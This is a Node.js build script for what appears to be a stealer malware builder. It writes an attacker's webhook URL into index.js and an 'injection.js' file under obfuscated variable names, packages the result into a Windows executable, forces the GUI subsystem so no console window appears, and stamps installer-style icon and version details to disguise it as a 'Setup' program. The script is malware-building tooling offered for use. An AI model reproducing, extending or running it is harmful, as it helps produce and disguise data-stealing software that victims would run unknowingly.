const fs = require('fs');
const path = require('path');
const { exec } = require('child_process');

const config = {
    webhook: "-",
    exeName: "BuiltPayload Setup",
    icon: null
};

async function build() {
    const resedit = await import('resedit');
    console.log('Preparing source files...');
    
    const tempIndexName = `index_build_temp.js`;
    const tempIndexPath = path.join(process.cwd(), tempIndexName);

    let sourceCode = fs.readFileSync(path.join(process.cwd(), 'index.js'), 'utf8');
    
    // Replace webhooks
    const webhookRegex = /const qwexrdsalak = ".*?";/;
    sourceCode = sourceCode.replace(webhookRegex, `const qwexrdsalak = "${config.webhook}";`);

    const debuggerRegex = /const debuggerWebhook = ".*?";/;
    sourceCode = sourceCode.replace(debuggerRegex, `const debuggerWebhook = "${config.webhook}";`);

    const injectionRegex = /const injectionWebhook = ".*?";/;
    sourceCode = sourceCode.replace(injectionRegex, `const injectionWebhook = "${config.webhook}";`);

    // Replace webhooks in injection.js
    let injectionCode = fs.readFileSync(path.join(process.cwd(), 'injection.js'), 'utf8');
    injectionCode = injectionCode.replace(/"%WEBHOOK%"/g, `"${config.webhook}"`);
    injectionCode = injectionCode.replace(/'%WEBHOOK%'/g, `"${config.webhook}"`);
    fs.writeFileSync(path.join(process.cwd(), 'injection.js'), injectionCode);

    // Set app name
    const nameRegex = /let appName = ".*?";/;
    sourceCode = sourceCode.replace(nameRegex, `let appName = "${config.exeName}";`);

    fs.writeFileSync(tempIndexPath, sourceCode);

    console.log('Bundling with PKG (This may take a while)...');

    const pkgCommand = `npx pkg "${tempIndexName}" --targets node18-win-x64 --output "${config.exeName}.exe" --options no-warnings`;
    
    exec(pkgCommand, { cwd: process.cwd() }, (err, stdout, stderr) => {
        // Cleanup the temporary script
        try {
            if (fs.existsSync(tempIndexPath)) fs.unlinkSync(tempIndexPath);
        } catch (e) {}

        if (err) {
            console.error('PKG Error:', stderr || err.message);
            return;
        }

        console.log('PKG Build Successful.');

        // Force Icon and GUI Subsystem using ResEdit
        const exePath = path.join(process.cwd(), `${config.exeName}.exe`);
        console.log('Patching EXE (Icon & Subsystem)...');
        
        try {
            const exeData = fs.readFileSync(exePath);
            const exe = resedit.NtExecutable.from(exeData);
            
            // FORCE GUI SUBSYSTEM (2)
            exe.subsystem = 2;

            const res = resedit.Resource.NtExecutableReader.read(exe);
            
            if (config.icon && fs.existsSync(config.icon)) {
                const iconFile = resedit.Resource.IconFile.from(fs.readFileSync(config.icon));
                resedit.Resource.ResourceUpdater.setup(res, iconFile);
            }
            
            // Add Version Info
            const vi = resedit.Resource.VersionInfo.from(res);
            if (vi.length > 0) {
                const v = vi[0];
                v.setEntry('FileDescription', 'BuiltPayload Setup');
                v.setEntry('ProductName', 'BuiltPayload');
                v.setEntry('OriginalFilename', 'BuiltPayload Setup.exe');
                v.outputToResource(res);
            }

            resedit.Resource.ResourceWriter.write(exe, res);
            const newExeData = exe.generate();
            fs.writeFileSync(exePath, Buffer.from(newExeData));
            
            console.log('EXE Patching successful! Icon & GUI applied.');
            console.log(`Final File: ${config.exeName}.exe`);
        } catch (innerErr) {
            console.error('Patching Error:', innerErr);
        }
    });
}

build();
